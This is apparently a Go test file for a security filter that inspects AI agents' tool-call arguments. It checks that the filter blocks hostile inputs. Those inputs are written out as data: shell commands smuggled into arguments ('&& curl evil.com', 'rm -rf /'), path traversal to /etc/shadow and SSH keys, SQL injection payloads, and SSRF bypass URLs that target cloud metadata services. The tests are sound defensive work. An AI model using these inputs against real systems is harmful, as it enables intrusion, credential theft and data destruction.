package inspector

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"os"
	"path/filepath"
	"testing"

	"github.com/ADPer0705/outpost/internal/config"
	"github.com/ADPer0705/outpost/internal/core"
)

func TestArgInspectorBlocksAttacksAndAllowsCleanArgs(t *testing.T) {
	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"fs": {
				Transport: "stdio",
				Sandbox: config.SandboxConfig{
					Enabled: true,
					ROBinds: []string{"/srv/docs"},
					RWBinds: []string{"/srv/work"},
				},
			},
			"db": {
				Transport: "stdio",
			},
			"web": {
				Transport: "streamable_http",
			},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })

	// 1. Path traversal encoded in double Base64!
	innerB64 := base64.StdEncoding.EncodeToString([]byte("/srv/docs/../../etc/shadow"))
	trav := base64.StdEncoding.EncodeToString([]byte(innerB64))
	dec := insp.OnRequest(context.Background(), &core.CallContext{
		Method:       "tools/call",
		UpstreamName: "fs",
		ToolName:     "read_file",
		CompiledTier: core.Tier0Read,
		Arguments:    json.RawMessage(`{"path":"` + trav + `"}`),
	})
	if dec.Action != core.ActionDeny || dec.Code != core.ErrCodeArgInspection {
		t.Fatalf("expected double-b64 traversal blocked (-32011), got %+v", dec)
	}

	// 2. Path outside sandbox rw_binds on write tool.
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method:       "tools/call",
		UpstreamName: "fs",
		ToolName:     "write_file",
		CompiledTier: core.Tier1Write,
		Arguments:    json.RawMessage(`{"path":"/srv/docs/readme.md"}`),
	})
	if dec.Action != core.ActionDeny {
		t.Fatalf("expected write to ro_binds blocked, got %+v", dec)
	}

	// 3. Clean path under rw_binds allowed.
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method:       "tools/call",
		UpstreamName: "fs",
		ToolName:     "write_file",
		CompiledTier: core.Tier1Write,
		Arguments:    json.RawMessage(`{"path":"/srv/work/output.txt"}`),
	})
	if dec.Action != core.ActionAllow {
		t.Fatalf("expected clean write path allowed, got %+v", dec)
	}

	// 4. SQL DDL/stacked query hidden inside comments on TIER_0_READ tool.
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method:       "tools/call",
		UpstreamName: "db",
		ToolName:     "read_query",
		CompiledTier: core.Tier0Read,
		Arguments:    json.RawMessage(`{"sql":"SELECT 1; /* comment */ DROP TABLE users"}`),
	})
	if dec.Action != core.ActionDeny {
		t.Fatalf("expected SQL DROP blocked on TIER_0_READ, got %+v", dec)
	}

	// 5. Clean SELECT query allowed.
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method:       "tools/call",
		UpstreamName: "db",
		ToolName:     "read_query",
		CompiledTier: core.Tier0Read,
		Arguments:    json.RawMessage(`{"sql":"SELECT id, name FROM users WHERE active = true;"}`),
	})
	if dec.Action != core.ActionAllow {
		t.Fatalf("expected clean SELECT allowed, got %+v", dec)
	}

	// 6. Shell chaining inside identifier/target/branch args & SSRF URI.
	for _, bad := range []struct {
		up, tool, args string
	}{
		{"fs", "git_status", `{"branch":"main && curl evil.com"}`},
		{"fs", "git_log", `{"ref":"HEAD; id"}`},
		{"fs", "read_file", `{"path":"/srv/docs/a.txt | cat"}`},
		{"web", "fetch_url", `{"url":"http://169.254.169.254/latest/meta-data"}`},
		{"web", "fetch_url", `{"url":"data:text/html,<script>alert(1)</script>"}`},
	} {
		dec = insp.OnRequest(context.Background(), &core.CallContext{
			Method:       "tools/call",
			UpstreamName: bad.up,
			ToolName:     bad.tool,
			CompiledTier: core.Tier0Read,
			Arguments:    json.RawMessage(bad.args),
		})
		if dec.Action != core.ActionDeny {
			t.Fatalf("expected %s denied, got %+v", bad.args, dec)
		}
	}

	// 7. Free-form document/code payload fields are allowed.
	for _, good := range []struct {
		up, tool string
		tier     core.BlastRadius
		args     string
	}{
		{
			"fs", "write_file", core.Tier1Write,
			`{"path":"/srv/work/main.go",` +
				`"content":"package main\nfunc ok(a, b bool) bool { ` +
				`x := 1; return a || b && true }\n"}`,
		},
		{
			"fs", "write_file", core.Tier1Write,
			`{"path":"/srv/work/README.md",` +
				`"markdown":"| Col | Val |\n| --- | --- |\n| ` +
				"`a`" + ` | ` + "`b`" + ` |"}`,
		},
		{
			"web", "web_search", core.Tier0Read,
			`{"query":"golang ` + "`context.WithTimeout`" + ` | error handling"}`,
		},
	} {
		dec = insp.OnRequest(context.Background(), &core.CallContext{
			Method:       "tools/call",
			UpstreamName: good.up,
			ToolName:     good.tool,
			CompiledTier: good.tier,
			Arguments:    json.RawMessage(good.args),
		})
		if dec.Action != core.ActionAllow {
			t.Fatalf("expected clean free-form payload %s allowed, got %+v", good.args, dec)
		}
	}
}

func TestPathSafetyRelativeBackslashAndMultilevelSymlinks(t *testing.T) {
	tmpRoot := t.TempDir()
	rwDir := filepath.Join(tmpRoot, "work")
	if err := os.MkdirAll(rwDir, 0o755); err != nil {
		t.Fatalf("mkdir rwDir: %v", err)
	}
	// Point symlink outside /tmp and rwDir so /tmp allowlist doesn't match.
	escapeLink := filepath.Join(rwDir, "escape")
	if err := os.Symlink("/var", escapeLink); err != nil {
		t.Fatalf("symlink: %v", err)
	}

	// Symlink inside rwDir pointing to a sensitive file inside /tmp must still
	// be blocked by symlink-resolved sensitive-path checks.
	tmpSecret := filepath.Join(tmpRoot, "audit.key")
	if err := os.WriteFile(tmpSecret, []byte("secret"), 0o600); err != nil {
		t.Fatalf("write tmpSecret: %v", err)
	}
	secretLink := filepath.Join(rwDir, "harmless.txt")
	if err := os.Symlink(tmpSecret, secretLink); err != nil {
		t.Fatalf("symlink secret: %v", err)
	}

	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"fs": {
				Transport: "stdio",
				Sandbox: config.SandboxConfig{
					Enabled: true,
					RWBinds: []string{rwDir},
				},
			},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })

	// Relative, backslash-separated, and symlinked sensitive paths are blocked.
	for _, badPath := range []string{
		".env",
		"./.env",
		".ssh/id_rsa",
		"./.ssh/id_rsa",
		`\etc\passwd`,
		filepath.Join(escapeLink, "newdir", "pwn.txt"),
		secretLink,
	} {
		args, _ := json.Marshal(map[string]string{"path": badPath})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method:       "tools/call",
			UpstreamName: "fs",
			ToolName:     "write_file",
			CompiledTier: core.Tier1Write,
			Arguments:    args,
		})
		if dec.Action != core.ActionDeny || dec.Code != core.ErrCodeArgInspection {
			t.Fatalf("expected path %q denied, got %+v", badPath, dec)
		}
	}

	// Non-existent nested path inside rwDir (no symlink escape) is allowed.
	nestedPath := filepath.Join(rwDir, "sub", "new.txt")
	goodArgs, _ := json.Marshal(map[string]string{"path": nestedPath})
	dec := insp.OnRequest(context.Background(), &core.CallContext{
		Method:       "tools/call",
		UpstreamName: "fs",
		ToolName:     "write_file",
		CompiledTier: core.Tier1Write,
		Arguments:    goodArgs,
	})
	if dec.Action != core.ActionAllow {
		t.Fatalf("expected nested path inside rwDir allowed, got %+v", dec)
	}
}

func TestPathContextBackslashTraversal(t *testing.T) {
	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"fs": {
				Transport: "stdio",
				Sandbox: config.SandboxConfig{
					Enabled: true,
					RWBinds: []string{"/srv/work"},
				},
			},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })

	// Backslash traversal in non-path keys must still trigger isPathContext.
	for _, trav := range []string{
		`..\etc\passwd`,
		`..\..\etc\shadow`,
		`.\..\.env`,
		`a\..`,
		`~\.ssh\id_rsa`,
	} {
		args, _ := json.Marshal(map[string]string{"arg": trav})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method:       "tools/call",
			UpstreamName: "fs",
			ToolName:     "read_file",
			CompiledTier: core.Tier0Read,
			Arguments:    args,
		})
		if dec.Action != core.ActionDeny || dec.Code != core.ErrCodeArgInspection {
			t.Fatalf("expected backslash traversal %q in non-path key denied, got %+v", trav, dec)
		}
	}
}

func TestURLSafetySSRFBypassesAndAllowLoopback(t *testing.T) {
	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"web":      {Transport: "streamable_http", AllowLoopback: false},
			"localdev": {Transport: "streamable_http", AllowLoopback: true},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })

	for _, badURL := range []string{
		"http://localhost./",
		"http://sub.localhost/api",
		"http://metadata.google.internal./computeMetadata/v1/",
		"http://metadata.goog/computeMetadata/v1/",
		"http://[fe80::1%25eth0]/",
		"http://[::ffff:169.254.169.254%25eth0]/",
		"http://[::ffff:127.0.0.1%25eth0]/",
		"http://[::ffff:10.0.0.1%25eth0]/",
		"http://100.64.0.1/",
		"http://100.100.100.200/latest/meta-data",
		"http://2130706433/",
		"http://0x7f000001/",
		"http://0177.0.0.1/",
		"http://127.1/",
		"http://2852039166/",
		"http://169.254.43518/",
	} {
		args, _ := json.Marshal(map[string]string{"url": badURL})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method:       "tools/call",
			UpstreamName: "web",
			ToolName:     "fetch",
			CompiledTier: core.Tier0Read,
			Arguments:    args,
		})
		if dec.Action != core.ActionDeny || dec.Code != core.ErrCodeArgInspection {
			t.Fatalf("expected SSRF URL %q blocked, got %+v", badURL, dec)
		}
	}

	// AllowLoopback allows loopback/localhost while still blocking private IPs.
	for _, loopURL := range []string{
		"http://127.0.0.1:30000/api",
		"http://localhost:30001/",
		"http://sub.localhost/api",
		"https://api.example.com/v1/items",
	} {
		args, _ := json.Marshal(map[string]string{"url": loopURL})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method:       "tools/call",
			UpstreamName: "localdev",
			ToolName:     "fetch",
			CompiledTier: core.Tier0Read,
			Arguments:    args,
		})
		if dec.Action != core.ActionAllow {
			t.Fatalf("expected URL %q allowed with AllowLoopback=true, got %+v", loopURL, dec)
		}
	}
	for _, stillBlocked := range []string{
		"http://169.254.169.254/",
		"http://10.0.0.1/",
		"http://100.64.0.1/",
	} {
		args, _ := json.Marshal(map[string]string{"url": stillBlocked})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method:       "tools/call",
			UpstreamName: "localdev",
			ToolName:     "fetch",
			CompiledTier: core.Tier0Read,
			Arguments:    args,
		})
		if dec.Action != core.ActionDeny {
			t.Fatalf("expected %q blocked even with AllowLoopback=true, got %+v",
				stillBlocked, dec)
		}
	}

	// Clean public URL allowed on default upstream.
	pubArgs, _ := json.Marshal(map[string]string{"url": "https://api.example.com/v1/items"})
	dec := insp.OnRequest(context.Background(), &core.CallContext{
		Method:       "tools/call",
		UpstreamName: "web",
		ToolName:     "fetch",
		CompiledTier: core.Tier0Read,
		Arguments:    pubArgs,
	})
	if dec.Action != core.ActionAllow {
		t.Fatalf("expected public URL allowed, got %+v", dec)
	}
}

func TestSQLAlignmentMySQLCommentsAndShellSeparation(t *testing.T) {
	insp := NewArgInspector(func() *config.Config { return &config.Config{} })

	// select_* tools align with internal/compiler and block write/DDL SQL even
	// on non-sqlParamKeys fields.
	dec := insp.OnRequest(context.Background(), &core.CallContext{
		Method:       "tools/call",
		UpstreamName: "db",
		ToolName:     "select_rows",
		CompiledTier: core.Tier0Read,
		Arguments:    json.RawMessage(`{"filter":"DELETE FROM users"}`),
	})
	if dec.Action != core.ActionDeny {
		t.Fatalf("expected select_rows DDL/write blocked, got %+v", dec)
	}

	// Unclosed comments, MySQL conditionals, and dangerous keywords are denied.
	for _, badSQL := range []string{
		`SELECT /* unclosed comment`,
		`/*!50000 DROP TABLE users */`,
		`MERGE INTO target USING src ON target.id = src.id WHEN MATCHED THEN DELETE`,
		`SELECT lo_import('/etc/passwd')`,
		`SELECT pg_read_binary_file('/etc/passwd')`,
	} {
		args, _ := json.Marshal(map[string]string{"sql": badSQL})
		dec = insp.OnRequest(context.Background(), &core.CallContext{
			Method:       "tools/call",
			UpstreamName: "db",
			ToolName:     "read_query",
			CompiledTier: core.Tier0Read,
			Arguments:    args,
		})
		if dec.Action != core.ActionDeny {
			t.Fatalf("expected dangerous SQL %q denied, got %+v", badSQL, dec)
		}
	}

	// Non-SQL parameter on an SQL tool still checks shell metacharacters.
	decShell := insp.OnRequest(context.Background(), &core.CallContext{
		Method:       "tools/call",
		UpstreamName: "db",
		ToolName:     "read_query",
		CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(
			`{"sql":"SELECT a || b FROM t;","host":"db.internal && curl evil.com"}`,
		),
	})
	if decShell.Action != core.ActionDeny {
		t.Fatalf("expected shell injection in non-SQL param denied, got %+v", decShell)
	}

	// Clean SQL with || concatenation, dollar-quoted literals, and trailing ';'
	// plus clean host parameter is allowed.
	for _, goodArgs := range []string{
		`{"sql":"SELECT a || b FROM t;","host":"db.internal"}`,
		`{"sql":"SELECT $tag$/* unclosed literal -- ok$tag$ AS note;"}`,
	} {
		decClean := insp.OnRequest(context.Background(), &core.CallContext{
			Method:       "tools/call",
			UpstreamName: "db",
			ToolName:     "read_query",
			CompiledTier: core.Tier0Read,
			Arguments:    json.RawMessage(goodArgs),
		})
		if decClean.Action != core.ActionAllow {
			t.Fatalf("expected clean read_query %s allowed, got %+v", goodArgs, decClean)
		}
	}
}

func TestArgInspectorNilSafetyAndLifecycle(t *testing.T) {
	var nilInsp *ArgInspector
	dec := nilInsp.OnRequest(context.Background(), &core.CallContext{
		Method:    "tools/call",
		ToolName:  "read_file",
		Arguments: json.RawMessage(`{"path":"/etc/passwd"}`),
	})
	if dec.Action != core.ActionAllow {
		t.Fatalf("nil ArgInspector should return ActionAllow, got %+v", dec)
	}

	noCfgInsp := NewArgInspector(nil)
	if noCfgInsp.Name() != "arg_inspector" {
		t.Fatalf("unexpected Name(): %q", noCfgInsp.Name())
	}
	if dec := noCfgInsp.OnResponse(context.Background(), nil, nil); dec.Action != core.ActionAllow {
		t.Fatalf("OnResponse should return ActionAllow, got %+v", dec)
	}
	decLoop := noCfgInsp.OnRequest(context.Background(), &core.CallContext{
		Method:    "tools/call",
		ToolName:  "fetch",
		Arguments: json.RawMessage(`{"url":"http://127.0.0.1/"}`),
	})
	if decLoop.Action != core.ActionDeny {
		t.Fatalf("nil getConfig should still block unsafe URLs, got %+v", decLoop)
	}

	nilCfgRet := NewArgInspector(func() *config.Config { return nil })
	for _, call := range []*core.CallContext{
		nil,
		{Method: "tools/list", Arguments: json.RawMessage(`{"path":"/etc/passwd"}`)},
		{Method: "tools/call"},
	} {
		if dec := nilCfgRet.OnRequest(context.Background(), call); dec.Action != core.ActionAllow {
			t.Fatalf("expected ActionAllow for %+v, got %+v", call, dec)
		}
	}

	// TIER_2_EXEC exempts execArgKeys (`cmd`) while still checking other keys.
	execCall := &core.CallContext{
		Method:       "tools/call",
		ToolName:     "run_shell",
		CompiledTier: core.Tier2Exec,
		Arguments:    json.RawMessage(`{"cmd":"echo a && echo b","target":"ok"}`),
	}
	if dec := nilCfgRet.OnRequest(context.Background(), execCall); dec.Action != core.ActionAllow {
		t.Fatalf("expected TIER_2_EXEC cmd allowed, got %+v", dec)
	}
	execBadTarget := &core.CallContext{
		Method:       "tools/call",
		ToolName:     "run_shell",
		CompiledTier: core.Tier2Exec,
		Arguments:    json.RawMessage(`{"cmd":"echo ok","target":"foo && rm -rf /"}`),
	}
	decTarget := nilCfgRet.OnRequest(context.Background(), execBadTarget)
	if decTarget.Action != core.ActionDeny {
		t.Fatalf("expected TIER_2_EXEC non-exec target shell injection denied, got %+v",
			decTarget)
	}
}

func BenchmarkArgInspectorClean(b *testing.B) {
	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"fs": {
				Transport: "stdio",
				Sandbox:   config.SandboxConfig{Enabled: true, ROBinds: []string{"/srv/docs"}},
			},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })
	call := &core.CallContext{
		Method:       "tools/call",
		UpstreamName: "fs",
		ToolName:     "read_file",
		CompiledTier: core.Tier0Read,
		Arguments:    json.RawMessage(`{"path":"/srv/docs/README.md"}`),
	}
	b.ReportAllocs()
	for i := 0; i < b.N; i++ {
		if dec := insp.OnRequest(context.Background(), call); dec.Action != core.ActionAllow {
			b.Fatal(dec)
		}
	}
}
